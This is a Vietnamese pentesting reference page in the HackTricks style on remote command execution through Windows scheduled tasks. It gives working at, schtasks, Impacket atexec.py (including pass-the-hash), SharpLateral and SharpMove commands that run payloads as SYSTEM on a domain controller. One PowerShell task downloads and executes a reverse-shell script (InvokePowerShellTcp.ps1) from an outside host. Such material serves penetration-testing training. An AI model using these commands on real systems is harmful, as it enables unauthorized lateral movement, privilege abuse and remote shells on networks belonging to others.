# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Cách thức hoạt động

Với quyền quản trị trên máy chủ Windows, người vận hành có thể tạo và khởi chạy tác vụ đã lên lịch từ xa. Tùy chọn `/S` chọn máy chủ từ xa, `/U` và `/P` cung cấp thông tin xác thực để tạo tác vụ khi cần, còn `/RU` chọn tài khoản chạy tác vụ. Lệnh được tham chiếu bởi `/TR` phải tồn tại trên hệ thống từ xa.<sup>[[1]](#references)</sup>

Lệnh `at` cũ hơn cũng có thể lên lịch chạy lệnh trên máy chủ từ xa khi dịch vụ Schedule đang chạy. Lệnh này thực thi các tác vụ đã lên lịch bằng tài khoản dịch vụ, thường là `SYSTEM`:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Tạo tác vụ rồi khởi chạy tác vụ:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Ví dụ:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Để tạo tác vụ lặp lại hằng tuần, hãy dùng lịch hằng tuần hợp lệ và chỉ định rõ ngày:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

Hành động của tác vụ cũng có thể gọi trực tiếp PowerShell. Ví dụ trong phòng lab sau đây tải xuống và chạy một tập lệnh; chỉ lưu trữ tải trọng trên cơ sở hạ tầng được cho phép dùng trong cuộc đánh giá:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

`atexec.py` của Impacket tự động hóa việc thực thi lệnh từ xa thông qua dịch vụ Task Scheduler và hỗ trợ xác thực bằng mật khẩu, hàm băm NTLM hoặc Kerberos.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` qua SMB

Thực thi lệnh thông qua Trình lập lịch tác vụ (dùng _\pipe\atsvc_ qua SMB).\
Trong **kali** , công cụ nằm tại /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral và SharpMove

SharpLateral cung cấp phương thức thực thi bằng tác vụ đã lên lịch:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove cung cấp một cách triển khai Task Scheduler khác:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Thông tin thêm về [**việc sử dụng schtasks với vé silver tại đây**](../active-directory-methodology/silver-ticket.md#host).

Xóa các tác vụ thử nghiệm sau khi sử dụng:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Microsoft Learn - tạo schtasks](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - lệnh `at`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
